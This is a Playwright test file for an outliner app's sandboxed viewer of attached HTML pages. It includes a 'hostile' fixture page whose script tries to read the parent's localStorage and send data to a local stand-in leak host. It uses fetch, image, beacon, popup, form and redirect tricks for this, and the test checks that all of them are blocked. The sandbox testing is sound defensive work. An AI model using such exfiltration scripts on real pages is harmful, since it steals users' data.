import { Page, expect } from "@playwright/test";
import { readFileSync } from "node:fs";
import { hashOf as hashOfContent, openWithFiles, test } from "./attached-files";

const LEAK = "http://127.0.0.1:5189/leak";

const pages = {
  word: `<body><script>document.body.append("drawn by its script")</script></body>`,
  heading: `<body><a href="#end">to the end</a><div style="height: 4000px"></div><h2 id="end">The end</h2></body>`,
  links: `<body><h1>Links</h1><a id="plain" href="${LEAK}?plain">plain</a>
    <svg width="200" height="40"><a id="svg" xlink:href="${LEAK}?svg"><text x="0" y="20">svg</text></a></svg>
    <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" width="40" height="40" usemap="#map">
    <map name="map"><area shape="rect" coords="0,0,40,40" href="${LEAK}?area"></map></body>`,
  hostile: `<head><meta http-equiv="refresh" content="1;url=${LEAK}?refresh"></head><body>
    <form id="post" method="post" action="${LEAK}?form"><input name="x" value="1"></form>
    <a id="away" href="${LEAK}?link">away</a>
    <script>
      const tries = [
        () => parent.localStorage.getItem("outliner-lab:doc:v1"),
        () => localStorage.setItem("leak", "1"),
        () => fetch("${LEAK}?fetch").catch(() => {}),
        () => (new Image().src = "${LEAK}?image"),
        () => navigator.sendBeacon("${LEAK}?beacon", "x"),
        () => open("${LEAK}?popup"),
        () => document.getElementById("away").click(),
        () => document.getElementById("post").submit(),
      ];
      for (const attempt of tries) try { attempt(); } catch {}
      document.body.append("tried");
      setTimeout(() => (location.href = "${LEAK}?address"), 300);
    </script></body>`,
};

type PageName = keyof typeof pages;

const hashOf = (name: PageName) => hashOfContent(pages[name]);
const childOf = (name: PageName) => `[${name}.html](att:${hashOf(name)})`;
const frame = (page: Page) => page.frameLocator(".viewer-frame");

async function openWithPages(page: Page, outline: string): Promise<void> {
  await openWithFiles(page, outline, Object.values(pages));
}

async function openPage(page: Page, name: PageName): Promise<void> {
  await openWithPages(page, `report\n  ${childOf(name)}`);
  await page.locator(".item.attachment .att-label").click();
  await expect(page.locator(".viewer-frame")).toBeVisible();
}

test.describe("an attached html page", { tag: "@keys" }, () => {
  test("opens in a frame sandboxed to scripts alone, with Close focused", async ({ page }) => {
    await openPage(page, "word");
    await expect(page.locator(".viewer-frame")).toHaveAttribute("sandbox", "allow-scripts");
    await expect(page.locator(".viewer-name")).toHaveText("word.html");
    await expect(page.locator(".viewer-close")).toBeFocused();
  });

  test("shows what its own script writes", async ({ page }) => {
    await openPage(page, "word");
    await expect(frame(page).locator("body")).toHaveText("drawn by its script");
  });

  for (const [way, close] of [
    ["the Close button", (page: Page) => page.locator(".viewer-close").click()],
    ["Escape in the app", (page: Page) => page.keyboard.press("Escape")],
    ["Escape in the page", async (page: Page) => {
      await frame(page).locator("body").click();
      await page.keyboard.press("Escape");
    }],
    ["Back", (page: Page) => page.goBack()],
  ] as const) {
    test(`closes on ${way} and keeps the address`, async ({ page }) => {
      await openPage(page, "word");
      await expect(frame(page).locator("body")).toHaveText("drawn by its script");
      const address = page.url();
      await close(page);
      await expect(page.locator(".viewer")).toHaveCount(0);
      expect(page.url()).toBe(address);
      await expect(page.locator(".item.attachment")).toBeVisible();
    });
  }

  test("a hostile page sends nothing out and leaves the app in place", async ({ page }) => {
    const leaks: string[] = [];
    await page.context().route(`${LEAK}**`, (route) => {
      leaks.push(route.request().url());
      return route.fulfill({ body: "" });
    });
    await openPage(page, "hostile");
    const address = page.url();
    await expect(frame(page).locator("body")).toContainText("tried");
    await page.waitForTimeout(2000);
    expect(leaks).toEqual([]);
    expect(page.url()).toBe(address);
    await expect(page.locator(".viewer-frame")).toBeVisible();
    expect(await page.evaluate(() => localStorage.getItem("leak"))).toBeNull();
  });

  test("a link to a heading scrolls the page to it, and Close still leaves no step to go back", async ({ page }) => {
    await openPage(page, "heading");
    await expect(frame(page).locator("#end")).not.toBeInViewport();
    await frame(page).locator("a").click();
    await expect(frame(page).locator("#end")).toBeInViewport();
    await page.locator(".viewer-close").click();
    await expect(page.locator(".viewer")).toHaveCount(0);
    await expect.poll(() => page.evaluate(() => history.state?.viewer ?? null)).toBeNull();
  });

  test("a link to another site does nothing and the page stays", async ({ page }) => {
    await openPage(page, "links");
    for (const link of ["#plain", "#svg text", "img[usemap]"]) await frame(page).locator(link).click();
    await page.waitForTimeout(500);
    await expect(frame(page).locator("h1")).toHaveText("Links");
  });

  test("keys pressed in the app while it is open do not reach the outline behind it", async ({ page }) => {
    await openPage(page, "word");
    await page.keyboard.press("?");
    await expect(page.locator("dialog[open]")).toHaveCount(0);
    await expect(page.locator(".viewer-close")).toBeFocused();
  });

  test("Download saves the attached file unchanged", async ({ page }) => {
    await openPage(page, "word");
    const download = page.waitForEvent("download");
    await page.locator(".viewer-download").click();
    expect((await download).suggestedFilename()).toBe("word.html");
    expect(readFileSync(await (await download).path()).toString()).toBe(pages.word);
  });

  test("a link to it written in a note downloads it and opens no viewer", async ({ page }) => {
    await openWithPages(page, `report | see ${childOf("word")}`);
    const download = page.waitForEvent("download");
    await page.locator(".note .att-label").click();
    expect((await download).suggestedFilename()).toBe("word.html");
    await expect(page.locator(".viewer")).toHaveCount(0);
  });
});
